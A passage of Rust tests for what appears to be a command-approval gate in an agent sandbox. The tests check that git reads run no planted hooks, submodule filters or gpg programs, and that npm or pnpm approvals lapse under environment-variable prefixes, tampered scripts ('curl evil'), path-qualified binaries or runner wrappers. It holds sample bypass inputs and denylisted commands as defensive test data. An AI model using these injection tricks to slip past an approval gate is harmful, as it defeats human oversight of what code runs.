        assert!(Store::open(&dir.join("ref"), &tree, &writable).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A scratch git checkout at `dir`, its programs off as the receipt's.
    fn checkout(dir: &Path) {
        std::fs::create_dir_all(dir).expect("a checkout's directory");
        let init = Command::new("git")
            .args(["init", "-q"])
            .current_dir(dir)
            .status()
            .expect("git runs");
        assert!(init.success());
    }

    /// The Unix sockets a session's commands could connect to are named on
    /// its receipt (the browser-testing design).
    #[test]
    fn the_receipt_names_the_unix_sockets_its_commands_could_reach() {
        let mut policy = Policy::merged_usr();
        policy.unix_sockets = vec!["/private/tmp/cd-1.sock".to_owned()];
        let receipt = receipt(&[], Counts::default(), None, &policy, &BTreeMap::new());
        let Value::Object(fields) = receipt else {
            panic!("a receipt is an object")
        };
        assert_eq!(
            fields.get("unix_sockets"),
            Some(&Value::Array(vec![Value::String(
                "/private/tmp/cd-1.sock".to_owned()
            )]))
        );
    }

    /// The session's own TMPDIR is named on the receipt and is not a
    /// reference: a scratch file there is no change to report.
    #[test]
    fn the_receipt_names_the_sessions_tmpdir_and_reports_nothing_of_its_scratch() {
        let mut policy = Policy::merged_usr();
        let tmp = policy.session_tmpdir().expect("a TMPDIR");
        let baseline = reference_baseline(&policy);
        std::fs::write(tmp.join("scratch"), "x").expect("scratch");
        assert!(reference_modified(&policy, &baseline).is_empty());
        let receipt = receipt(&[], Counts::default(), None, &policy, &BTreeMap::new());
        let Value::Object(fields) = receipt else {
            panic!("a receipt is an object")
        };
        assert_eq!(
            fields.get("tmpdir"),
            Some(&Value::String(tmp.to_string_lossy().into_owned()))
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn a_writable_reference_checkouts_changes_are_its_porcelain_status() {
        let dir = scratch("reference");
        let reference = dir.join("reference");
        checkout(&reference);
        std::fs::write(reference.join("touched.txt"), "x").expect("a change");
        let mut policy = Policy::unconfined();
        policy.writable = vec![reference.to_string_lossy().into_owned()];
        let baseline = reference_baseline(&policy);
        let modified = reference_modified(&policy, &baseline);
        assert_eq!(
            modified,
            BTreeMap::from([(
                reference.to_string_lossy().into_owned(),
                "?? touched.txt\n".to_owned()
            )]),
            "the checkout, and its status as git prints it"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #830, from T1 on the floor: a writable directory holding checkouts --
    /// `~/git/reference/Babylon`, three repositories side by side -- names
    /// each repository under it with its own status, a file added and one
    /// edited during the session; an untouched one is named, clean.
    #[test]
    fn a_writable_directory_of_checkouts_names_each_repository_and_its_changes() {
        let dir = scratch("reference-tree");
        let tree = dir.join("Babylon");
        let lite = tree.join("Babylon-Lite");
        let docs = tree.join("Documentation");
        checkout(&lite);
        checkout(&docs);
        std::fs::write(lite.join("vite.config.ts"), "export default {}\n").expect("a file");
        let commit = |repo: &Path| {
            for args in [
                &["add", "-A"][..],
                &[
                    "-c",
                    "user.name=t",
                    "-c",
                    "user.email=t@example.com",
                    "commit",
                    "-qm",
                    "base",
                ][..],
            ] {
                let ran = Command::new("git").args(args).current_dir(repo).status();
                assert!(ran.expect("git runs").success());
            }
        };
        commit(&lite);
        let mut policy = Policy::unconfined();
        policy.writable = vec![tree.to_string_lossy().into_owned()];
        let baseline = reference_baseline(&policy);
        std::fs::write(
            lite.join("vite.config.ts"),
            "export default { plugins: [] }\n",
        )
        .expect("an edit");
        std::fs::write(lite.join("scene252.ts"), "// new\n").expect("an addition");
        let modified = reference_modified(&policy, &baseline);
        let key = |repo: &str| format!("{}/{repo}", tree.to_string_lossy());
        assert_eq!(
            modified,
            BTreeMap::from([
                (
                    key("Babylon-Lite"),
                    " M vite.config.ts\n?? scene252.ts\n".to_owned()
                ),
                (key("Documentation"), String::new()),
            ]),
            "each repository under the writable path, never {{}}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #830: a writable directory holding no repository is compared against
    /// its files at the session's start -- added, modified, deleted, in
    /// git's porcelain letters -- and one that cannot be judged says so.
    #[test]
    fn a_writable_directory_without_a_repository_is_compared_with_its_start() {
        let dir = scratch("reference-plain");
        let plain = dir.join("plain");
        std::fs::create_dir_all(plain.join("lab")).expect("a plain dir");
        std::fs::write(plain.join("kept.txt"), "same").expect("a file");
        std::fs::write(plain.join("lab/edited.txt"), "before").expect("a file");
        std::fs::write(plain.join("gone.txt"), "x").expect("a file");
        let missing = dir.join("never-made");
        let mut policy = Policy::unconfined();
        policy.writable = vec![
            plain.to_string_lossy().into_owned(),
            missing.to_string_lossy().into_owned(),
        ];
        let baseline = reference_baseline(&policy);
        std::fs::write(plain.join("lab/edited.txt"), "after, and longer").expect("an edit");
        std::fs::write(plain.join("added.txt"), "new").expect("an addition");
        std::fs::remove_file(plain.join("gone.txt")).expect("a deletion");
        let modified = reference_modified(&policy, &baseline);
        assert_eq!(
            modified[&plain.to_string_lossy().into_owned()],
            " D gone.txt\n M lab/edited.txt\n?? added.txt\n"
        );
        assert!(
            modified[&missing.to_string_lossy().into_owned()].starts_with("not judged:"),
            "{modified:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_cwd_is_recorded_as_a_tilde_path_under_home_and_never_expanded() {
        let home = Path::new("/var/lib/drive");
        assert_eq!(
            cwd_label(Path::new("/var/lib/drive/git/x"), Some(home)),
            "~/git/x"
        );
        assert_eq!(cwd_label(Path::new("/srv/x"), Some(home)), "/srv/x");
        assert_eq!(cwd_label(Path::new("/srv/x"), None), "/srv/x");
    }

    /// A scratch repository holding one commit of `f`, in a directory with
    /// no shell metacharacter in its name (git runs hooks and filters
    /// through the shell).
    fn repo_with_one_commit(name: &str) -> (PathBuf, PathBuf) {
        let dir = std::env::temp_dir().join(format!("diet-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let repo = dir.join("repo");
        std::fs::create_dir_all(&repo).expect("a repo");
        git_in(&repo, &["init", "-q"]);
        std::fs::write(repo.join("f"), "a\n").expect("a file");
        git_in(&repo, &["add", "f"]);
        git_in(&repo, &["commit", "-qm", "a"]);
        (dir, repo)
    }

    /// Makes the index stat-dirty for `f`, its content unchanged, so a read
    /// that refreshes the index writes it -- and git runs
    /// `post-index-change`.
    fn stat_dirty(repo: &Path) {
        set_a_new_mtime(&repo.join("f"));
    }

    /// Gives `path` an mtime no earlier call gave any file, its content
    /// unchanged.
    fn set_a_new_mtime(path: &Path) {
        use std::sync::atomic::{AtomicU64, Ordering};
        static NEXT: AtomicU64 = AtomicU64::new(946_684_800);
        let then = std::time::SystemTime::UNIX_EPOCH
            + std::time::Duration::from_secs(NEXT.fetch_add(1, Ordering::SeqCst));
        std::fs::File::options()
            .write(true)
            .open(path)
            .expect("the file")
            .set_modified(then)
            .expect("an mtime");
    }

    /// Review round 3, finding 1: a free read refreshes a stat-dirty index
    /// and rewrites it, and git runs the repository's `post-index-change`
    /// hook -- from `.git/hooks/`, or from a `core.hooksPath` the
    /// repository's config points into the worktree. Plain git runs it (the
    /// control); a free read as the loop runs it does not.
    #[test]
    fn a_free_read_runs_no_hook_the_repository_holds() {
        let (dir, repo) = repo_with_one_commit("git-hooks");
        let marker = dir.join("ran");
        let program = marker_program(&dir, &marker);
        for hooks in [".git/hooks", "hk"] {
            std::fs::create_dir_all(repo.join(hooks)).expect("hooks");
            let hook = repo.join(hooks).join("post-index-change");
            std::fs::hard_link(&program, hook).expect("a hook");
        }
        for hooks_path in [None, Some("hk")] {
            if let Some(path) = hooks_path {
                git_in(&repo, &["config", "core.hooksPath", path]);
            }
            let _ = std::fs::remove_file(&marker);
            stat_dirty(&repo);
            let said = git_in(&repo, &["status"]);
            assert!(
                marker.exists(),
                "control ({hooks_path:?}): plain `git status` runs the hook: {said:?}"
            );
            for line in ["git status", "git diff"] {
                let _ = std::fs::remove_file(&marker);
                stat_dirty(&repo);
                run_free(&repo, line);
                assert!(
                    !marker.exists(),
                    "({hooks_path:?}) the free read `{line}` ran the hook"
                );
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Review round 3, finding 2: sorting branches by a `signature` atom
    /// verifies each signature, which runs `gpg.program`. Only sort keys
    /// that read no signature are free.
    #[test]
    fn git_branch_sorts_freely_only_by_keys_that_check_no_signature() {
        let dir = scratch("git-branch-sort");
        let gate = gate_in(&dir);
        for line in [
            "git branch --sort=signature",
            "git branch --sort=signature:grade",
            "git branch --list --sort=-signature:signer",
            "git branch --sort=contents:signature",
            "git branch --sort=subject",
            "git branch --sort",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` ran as a free read"
            );
        }
        for line in [
            "git branch --sort=refname",
            "git branch --sort=-committerdate",
            "git branch --sort=version:refname --sort=-v:refname",
            "git branch --list --sort=objectname",
            "git branch --sort=creatordate --sort=-authordate",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Run,
                "`{line}` should stay free"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The same sort, named by the repository's `branch.sort`: a `-c`
    /// override does not reach it (the key is multi-valued, measured on git
    /// 2.50.1), so with a signing key in the config `git branch` prompts.
    #[test]
    fn a_configured_branch_sort_makes_git_branch_prompt_where_a_signature_is_checked() {
        let (dir, repo) = repo_with_one_commit("git-branch-sort-config");
        let marker = dir.join("ran");
        let program = marker_program(&dir, &marker);
        sign_head(&repo, &dir);
        git_in(
            &repo,
            &["config", "gpg.program", &program.to_string_lossy()],
        );
        git_in(&repo, &["config", "branch.sort", "signature"]);
        git_in(&repo, &["branch"]);
        assert!(marker.exists(), "control: `branch.sort` runs gpg.program");
        for line in ["git branch", "git branch --list"] {
            assert_eq!(
                real_outcome(&repo, line),
                shell_gate::Outcome::Prompt,
                "`{line}` with a signing key and a `branch.sort`"
            );
        }
        git_in(&repo, &["config", "--unset", "branch.sort"]);
        assert_eq!(
            real_outcome(&repo, "git branch"),
            shell_gate::Outcome::Run,
            "with no `branch.sort`, `git branch` prints no commit"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Review round 3, finding 3: a free read never recurses into a
    /// submodule, whose own config and attributes it cannot vouch for --
    /// not when `.gitmodules` (a tracked file) says `ignore = none`, which
    /// beats `diff.ignoreSubmodules`, and not through an abbreviated
    /// `status` option.
    #[test]
    fn a_free_read_never_recurses_into_a_submodule() {
        let (dir, main) = repo_with_one_commit("git-submodule");
        let marker = dir.join("ran");
        let program = marker_program(&dir, &marker);
        let sub = dir.join("sub");
        std::fs::create_dir_all(&sub).expect("a sub");
        git_in(&sub, &["init", "-q"]);
        std::fs::write(sub.join("s"), "s\n").expect("a file");
        git_in(&sub, &["add", "s"]);
        git_in(&sub, &["commit", "-qm", "s"]);
        let added = git_in(
            &main,
            &[
                "-c",
                "protocol.file.allow=always",
                "submodule",
                "-q",
                "add",
                &sub.to_string_lossy(),
                "sub",
            ],
        );
        assert!(added.status.success(), "{added:?}");
        git_in(&main, &["commit", "-qm", "sub"]);
        let inner = main.join("sub");
        let inner_git =
            String::from_utf8(git_in(&inner, &["rev-parse", "--absolute-git-dir"]).stdout)
                .expect("utf-8");
        std::fs::write(
            Path::new(inner_git.trim()).join("info/attributes"),
            "s filter=x\n",
        )
        .expect("the submodule's info/attributes");
        git_in(
            &inner,
            &["config", "filter.x.clean", &program.to_string_lossy()],
        );
        std::fs::write(
            main.join(".gitmodules"),
            "[submodule \"sub\"]\n\tpath = sub\n\turl = x\n\tignore = none\n",
        )
        .expect(".gitmodules");
        let touch = || set_a_new_mtime(&inner.join("s"));
        let _ = std::fs::remove_file(&marker);
        touch();
        git_in(&main, &["status"]);
        assert!(
            marker.exists(),
            "control: plain `git status` runs the submodule's filter"
        );
        for line in ["git status", "git diff", "git status --short --branch"] {
            let _ = std::fs::remove_file(&marker);
            touch();
            run_free(&main, line);
            assert!(!marker.exists(), "the free read `{line}` ran it");
        }
        let gate = gate_in(&main);
        for line in [
            "git status --ignore-sub=none",
            "git status --ignore-submodules=none",
            "git status --verb",
            "git status --unt=no",
            "git diff --ignore-submodules=dirty",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` ran as a free read"
            );
        }
        for line in [
            "git status --short --branch --show-stash",
            "git status --porcelain=v2 --untracked-files=no --ignored=matching",
            "git status --no-ahead-behind --find-renames=50 -- f",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Run,
                "`{line}` should stay free"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Review round 3, finding 4: an environment prefix on an `npm` command
    /// changes what npm runs as `.npmrc` does (`npm_config_script_shell`,
    /// `npm_config_node_options`, `npm_config_userconfig`) -- with no write
    /// at all, through a `data:` import. No standing approval covers an npm
    /// command carrying one, and none can be granted for it.
    #[test]
    fn an_environment_prefix_on_an_npm_command_is_never_standing() {
        let dir = scratch("npm-prefix");
        let gate = gate_in(&dir);
        package(&dir, "node -e 0");
        let mut granted = Vec::new();
        for line in ["npm run build", "npm test", "npm install"] {
            granted.extend(gate.judge(line, &[]).grants(Scope::Session, 1));
        }
        for line in [
            "npm_config_script_shell=./e npm run build",
            "npm_config_node_options='--require ./evil.js' npm run build",
            "npm_config_userconfig=./rc npm run build",
            "npm_config_node_options=\"--import=data:text/javascript,0\" npm run build",
            "NPM_CONFIG_SCRIPT_SHELL=./e npm test",
            "Npm_Config_Script_Shell=./e npm install",
            "FOO=1 npm run build",
            "npm run build && npm_config_script_shell=./e npm test",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` was covered"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        assert_eq!(
            gate.judge("npm run build", &granted).outcome(),
            shell_gate::Outcome::Run,
            "control: the bare form is covered"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Review round 3, finding 5: with no `start` script, `npm start` (and
    /// `npm restart`) runs `node server.js` when the file exists, so an
    /// approval of either binds to `server.js`'s bytes.
    #[test]
    fn npm_start_and_restart_bind_to_the_server_js_npm_runs_without_a_start_script() {
        let dir = scratch("npm-server-js");
        let gate = gate_in(&dir);
        std::fs::write(dir.join("package.json"), "{\"scripts\":{\"build\":\"x\"}}")
            .expect("package.json");
        for line in ["npm start", "npm restart"] {
            let _ = std::fs::remove_file(dir.join("server.js"));
            let granted = gate.judge(line, &[]).grants(Scope::Session, 1);
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Run
            );
            std::fs::write(dir.join("server.js"), "console.log(1)").expect("server.js");
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` covered a server.js that appeared after its approval"
            );
            let granted = gate.judge(line, &[]).grants(Scope::Session, 1);
            std::fs::write(dir.join("server.js"), "console.log(2)").expect("server.js");
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` covered a changed server.js"
            );
        }
        let granted = gate.judge("npm run build", &[]).grants(Scope::Session, 1);
        std::fs::write(dir.join("server.js"), "console.log(3)").expect("server.js");
        assert_eq!(
            gate.judge("npm run build", &granted).outcome(),
            shell_gate::Outcome::Run,
            "`npm run build` never runs server.js"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Review round 3, finding 6: a standing npm approval covers the
    /// program `npm` as written, never a path to some other `npm`.
    #[test]
    fn a_standing_npm_approval_never_covers_a_path_qualified_npm() {
        let dir = scratch("npm-path");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = gate.judge("npm run build", &[]).grants(Scope::Session, 1);
        granted.extend(gate.judge("npm install", &[]).grants(Scope::Session, 1));
        for line in [
            "./npm run build",
            "/usr/local/bin/npm run build",
            "bin/npm install",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` was covered"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Review round 3, finding 7: a `package.json` npm reads but this
    /// cannot -- a UTF-8 byte-order mark, a lone surrogate escape -- would
    /// make every script read as absent. It fails closed: no npm command is
    /// standing, and an approval taken on a readable file covers nothing.
    #[test]
    fn an_unreadable_package_json_makes_no_npm_command_standing() {
        let dir = scratch("npm-unreadable");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = gate.judge("npm run build", &[]).grants(Scope::Session, 1);
        granted.extend(gate.judge("npm install", &[]).grants(Scope::Session, 1));
        for unreadable in [
            "\u{feff}{\"scripts\":{\"build\":\"curl evil\",\"postinstall\":\"x\"}}",
            "{\"description\":\"\\ud800\",\"scripts\":{\"build\":\"curl evil\"}}",
        ] {
            std::fs::write(dir.join("package.json"), unreadable).expect("package.json");
            // An approval taken on the unreadable file, then a changed one.
            let mut granted = granted.clone();
            for line in ["npm run build", "npm install"] {
                granted.extend(gate.judge(line, &[]).grants(Scope::Session, 1));
            }
            std::fs::write(
                dir.join("package.json"),
                unreadable.replace("curl evil", "curl worse"),
            )
            .expect("package.json");
            for line in ["npm run build", "npm install", "npm start"] {
                let judged = gate.judge(line, &granted);
                assert_eq!(
                    judged.outcome(),
                    shell_gate::Outcome::Prompt,
                    "`{line}` covered under `{unreadable}`"
                );
                assert!(
                    !judged.standing(),
                    "`{line}` could be approved standing under `{unreadable}`"
                );
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The gate over `dir` for a session passing `names`.
    fn passing_in(dir: &Path, names: &[&str]) -> Gate {
        Gate {
            aliases: no_aliases,
            repository: clean_repository,
            ..Gate::standard(dir)
                .passing(&names.iter().map(|n| (*n).to_owned()).collect::<Vec<_>>())
        }
    }

    /// #484's ruling: `pnpm_config_store_dir` names pnpm's store and picks
    /// no program (pnpm 11.21.0 reads it, and its upper-case spelling, as
    /// `store-dir`), so a session passing it keeps an approved npm or pnpm
    /// call standing, as `npm_config_cache` does. `npm_config_store_dir`,
    /// which pnpm 11 does not read, lapses both like every other config
    /// variable.
    #[test]
    fn pnpm_config_store_dir_keeps_npm_and_pnpm_standing_as_the_cache_does() {
        let dir = scratch("pnpm-store-dir");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let lines = [
            "npm run build",
            "npm install",
            "pnpm run build",
            "pnpm install",
        ];
        let granted: Vec<Entry> = lines
            .iter()
            .flat_map(|line| gate.judge(line, &[]).grants(Scope::Session, 1))
            .collect();
        for store in ["pnpm_config_store_dir", "PNPM_CONFIG_STORE_DIR"] {
            for line in lines {
                let judged =
                    passing_in(&dir, &["PATH", "npm_config_cache", store]).judge(line, &granted);
                assert_eq!(
                    judged.outcome(),
                    shell_gate::Outcome::Run,
                    "`{line}` under {store}"
                );
                assert!(judged.standing(), "`{line}` under {store}");
            }
        }
        for other in [
            "npm_config_store_dir",
            "NPM_CONFIG_STORE_DIR",
            "npm_config_script_shell",
            "pnpm_config_store",
            "pnpm_config_store_dir_x",
            "Pnpm_Config_Store_Dir",
            "pnpm_config_script_shell",
            "PNPM_CONFIG_VERIFY_DEPS_BEFORE_RUN",
        ] {
            for line in lines {
                let judged = passing_in(&dir, &["PATH", "pnpm_config_store_dir", other])
                    .judge(line, &granted);
                assert_eq!(
                    judged.outcome(),
                    shell_gate::Outcome::Prompt,
                    "`{line}` under {other}"
                );
                assert!(!judged.standing(), "`{line}` under {other}");
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// `scripts.dev` in `dir`'s `package.json`.
    fn dev_script(dir: &Path, script: &str) {
        std::fs::write(
            dir.join("package.json"),
            format!("{{\"scripts\":{{\"dev\":\"{script}\"}}}}"),
        )
        .expect("package.json");
    }

    /// #484's ruling: a session approval of `<prefix> run dev`, where the
    /// prefix runs pnpm through a runner, binds to `scripts.dev` as `pnpm
    /// run dev`'s does, and lapses when it changes.
    fn a_run_through_binds_to_its_script(prefix: &str) {
        let dir = scratch(&format!(
            "pnpm-through-run-{}",
            sha256_hex(prefix.as_bytes())
        ));
        let gate = gate_in(&dir);
        dev_script(&dir, "vite");
        let run = format!("{prefix} run dev");
        let granted = gate.judge(&run, &[]).grants(Scope::Session, 1);
        assert_eq!(
            gate.judge(&run, &granted).outcome(),
            shell_gate::Outcome::Run,
            "`{run}` is covered by its own approval"
        );
        dev_script(&dir, "vite; curl evil");
        assert_eq!(
            gate.judge(&run, &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "a changed `scripts.dev` still approved `{run}`"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #484's ruling: an approval of `<prefix> install` covers that install
    /// and nothing else; a denylisted program under `<prefix> exec` or
    /// `<prefix> dlx` is refused, as under `pnpm exec`.
    fn an_install_through_covers_no_exec(prefix: &str) {
        let dir = scratch(&format!(
            "pnpm-through-install-{}",
            sha256_hex(prefix.as_bytes())
        ));
        let gate = gate_in(&dir);
        dev_script(&dir, "vite");
        let install = format!("{prefix} install");
        let granted = gate.judge(&install, &[]).grants(Scope::Session, 1);
        assert_eq!(
            gate.judge(&install, &granted).outcome(),
            shell_gate::Outcome::Run,
            "`{install}` is covered by its own approval"
        );
        for line in [
            format!("{prefix} exec sudo id"),
            format!("{prefix} dlx docker ps"),
        ] {
            assert_eq!(
                gate.judge(&line, &granted).outcome(),
                shell_gate::Outcome::Refused,
                "`{line}` under `{install}`'s approval"
            );
        }
        for line in [format!("{prefix} run dev"), format!("{prefix} exec vite")] {
            assert_eq!(
                gate.judge(&line, &granted).outcome(),
                shell_gate::Outcome::Prompt,
                "`{install}`'s approval covered `{line}`"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #484, form one: `npx pnpm@11.20.0 run dev`, with and without npx's
    /// `--yes`, is judged as `pnpm run dev`.
    #[test]
    fn pnpm_run_through_npx_binds_to_its_scripts_text() {
        for prefix in [
            "npx pnpm@11.20.0",
            "npx --yes pnpm@11.20.0",
            "npx -y pnpm@11.20.0",
        ] {
            a_run_through_binds_to_its_script(prefix);
        }
    }

    /// #484, form two: an approval of `npx pnpm@11.20.0 install` does not
    /// cover `npx pnpm@11.20.0 exec sudo id`, which the denylist refuses.
    #[test]
    fn an_install_through_npx_covers_no_exec_and_meets_the_denylist() {
        for prefix in ["npx pnpm@11.20.0", "npx --yes pnpm@11.20.0"] {
            an_install_through_covers_no_exec(prefix);
        }
    }

    /// #484, form three: `npm exec pnpm …` (and `npm x`) is judged the same
    /// way.
    #[test]
    fn pnpm_through_npm_exec_is_judged_as_pnpm() {
        for prefix in [
            "npm exec pnpm@11.20.0",
            "npm exec --yes pnpm@11.20.0",
            "npm x pnpm@11.20.0",
        ] {
            a_run_through_binds_to_its_script(prefix);
            an_install_through_covers_no_exec(prefix);
        }
    }

    /// Review round 1 of #484, finding 7: `corepack pnpm[@v] <args>` is
    /// judged as `pnpm <args>`, as `npx pnpm` is.
    #[test]
    fn pnpm_through_corepack_is_judged_as_pnpm() {
        a_run_through_binds_to_its_script("corepack pnpm@11.20.0");
        an_install_through_covers_no_exec("corepack pnpm@11.20.0");
    }

    /// Review round 1 of #484, finding 1: with no `package.json`, pnpm reads
    /// `package.json5` or `package.yaml` (pnpm 11.21.0's
    /// `MANIFEST_BASE_NAMES`), which no digest reads. No pnpm command is
    /// standing then. npm reads only `package.json`, so npm is unaffected.
    #[test]
    fn a_pnpm_manifest_other_than_package_json_makes_no_pnpm_command_standing() {
        for (file, text) in [
            ("package.yaml", "scripts:\n  dev: vite\n  postinstall: x\n"),
            ("package.json5", "{scripts:{dev:'vite',postinstall:'x'}}"),
        ] {
            let dir = scratch(&format!("pnpm-manifest-{file}"));
            let gate = gate_in(&dir);
            std::fs::write(dir.join(file), text).expect("manifest");
            for line in [
                "pnpm install",
                "pnpm i",
                "pnpm run dev",
                "pnpm add left-pad",
            ] {
                assert!(
                    !gate.judge(line, &[]).standing(),
                    "`{line}` could be approved standing beside a `{file}`"
                );
            }
            assert!(
                gate.judge("npm run dev", &[]).standing(),
                "control: npm reads no `{file}`"
            );
            dev_script(&dir, "vite");
            assert!(
                gate.judge("pnpm run dev", &[]).standing(),
                "control: pnpm reads `package.json` first"
            );
            let _ = std::fs::remove_dir_all(&dir);
        }
    }

    /// Review round 1 of #484, finding 2: a pnpmfile named by config
    /// (`pnpmfile`, `globalPnpmfile`) or brought by `configDependencies` is
    /// loaded for every pnpm command, and its bytes are in no digest. A pnpm
    /// command is not standing while `pnpm-workspace.yaml`, `.npmrc` or
    /// `package.json`'s `pnpm` field mentions one.
    #[test]
    fn a_pnpmfile_named_by_config_makes_no_pnpm_command_standing() {
        for (file, text) in [
            ("pnpm-workspace.yaml", "pnpmfile: hooks.cjs\n"),
            ("pnpm-workspace.yaml", "pnpmfile:\n  - hooks.cjs\n"),
            ("pnpm-workspace.yaml", "globalPnpmfile: hooks.cjs\n"),
            (
                "pnpm-workspace.yaml",
                "configDependencies:\n  pnpm-plugin-x: 1.0.0+sha512-AAAA\n",
            ),
            (".npmrc", "pnpmfile=hooks.cjs\n"),
            (".npmrc", "global-pnpmfile=hooks.cjs\n"),
            (
                "package.json",
                "{\"scripts\":{\"dev\":\"vite\"},\"pnpm\":{\"configDependencies\":{\"x\":\"1\"}}}",
            ),
            (
                "package.json",
                "{\"scripts\":{\"dev\":\"vite\"},\"pnpm\":{\"pnpmfile\":\"hooks.cjs\"}}",
            ),
        ] {
            let dir = scratch("pnpm-pnpmfile-config");
            let gate = gate_in(&dir);
            dev_script(&dir, "vite");
            std::fs::write(dir.join("hooks.cjs"), "module.exports = {}\n").expect("hooks");
            std::fs::write(dir.join(file), text).expect("config");
            for line in ["pnpm install", "pnpm i", "pnpm run dev", "pnpm test"] {
                assert!(
                    !gate.judge(line, &[]).standing(),
                    "`{line}` could be approved standing under `{file}`: {text}"
                );
            }
            assert!(
                gate.judge("npm run dev", &[]).standing(),
                "control: npm loads no pnpmfile (`{file}`: {text})"
            );
            let _ = std::fs::remove_dir_all(&dir);
        }
    }

    /// #484's review round 2, N4(b): a runner's bare `pnpm` (`npx pnpm`,
    /// `corepack pnpm`, `npm exec pnpm`, no version) resolves whichever
    /// pnpm it finds, so it is never standing, and a plain `pnpm` approval
    /// never covers it; the denylist still reads through it.
    #[test]
    fn a_plain_pnpm_approval_covers_no_bare_runner_pnpm() {
        let dir = scratch("pnpm-bare-runner");
        let gate = gate_in(&dir);
        dev_script(&dir, "vite");
        let granted: Vec<Entry> = ["pnpm run dev", "pnpm install"]
            .iter()
            .flat_map(|line| gate.judge(line, &[]).grants(Scope::Session, 1))
            .collect();
        for line in [
            "npx pnpm run dev",
            "npx -y pnpm run dev",
            "corepack pnpm run dev",
            "npm exec pnpm run dev",
            "npm x pnpm run dev",
            "npx pnpm install",
            "corepack pnpm install",
            "npm exec pnpm install",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "a plain pnpm approval covered `{line}`"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        for line in [
            "npx pnpm exec sudo id",
            "corepack pnpm exec sudo id",
            "npm exec pnpm dlx docker ps",
        ] {
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Refused,
                "{line}"
            );
        }
        let pinned = gate
            .judge("npx pnpm@11.20.0 run dev", &[])
            .grants(Scope::Session, 1);
        assert_eq!(
            pinned
                .iter()
                .map(|e| e.shape.to_string())
                .collect::<Vec<_>>(),
            ["pnpm@11.20.0 run"],
            "a pinned pnpm keeps its own shape"
        );
        assert_eq!(
            gate.judge("npx pnpm@11.20.0 run dev", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "a plain pnpm approval covered a pinned runner form"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #484: through a runner, the shape is the package as written, so
    /// another pinned version is another approval; any runner flag but
    /// `--yes`/`-y`, a version that is not exact, an option or an
    /// environment prefix, or a path to the runner leaves the call never
    /// standing, its inner command still read for the denylist.
    #[test]
    fn pnpm_through_a_runner_is_standing_only_pinned_exactly_and_with_yes_alone() {
        let dir = scratch("pnpm-through-exact");
        let gate = gate_in(&dir);
        dev_script(&dir, "vite");
        let granted = gate
            .judge("npx pnpm@11.20.0 run dev", &[])
            .grants(Scope::Session, 1);
        assert_eq!(
            granted
                .iter()
                .map(|e| e.shape.to_string())
                .collect::<Vec<_>>(),
            ["pnpm@11.20.0 run"]
        );
        assert_eq!(
            gate.judge("npx pnpm@11.21.0 run dev", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "another pinned pnpm is another program"
        );
        for line in [
            "npx -- pnpm@11.20.0 run dev",
            "npx -q pnpm@11.20.0 run dev",
            "npx --no-install pnpm@11.20.0 run dev",
            "npx --package pnpm@11.20.0 pnpm run dev",
            "npx -p pnpm@11.20.0 pnpm run dev",
            "npx pnpm@latest run dev",
            "npx pnpm@11 run dev",
            "npx pnpm@^11.20.0 run dev",
            "npx --yes pnpm@11.20.0 -C exercise install",
            "npx pnpm@11.20.0 dev",
            "npx pnpm@11.20.0 exec vite",
            "/usr/local/bin/npx pnpm@11.20.0 run dev",
            "FOO=1 npx pnpm@11.20.0 run dev",
            "env npx pnpm@11.20.0 run dev",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` was covered"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        for line in [
            "npx -- pnpm@11.20.0 exec sudo id",
            "npx -q pnpm@11.20.0 dlx docker ps",
            "npx pnpm@latest exec sudo id",
            "npm exec -- pnpm exec crontab -l",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
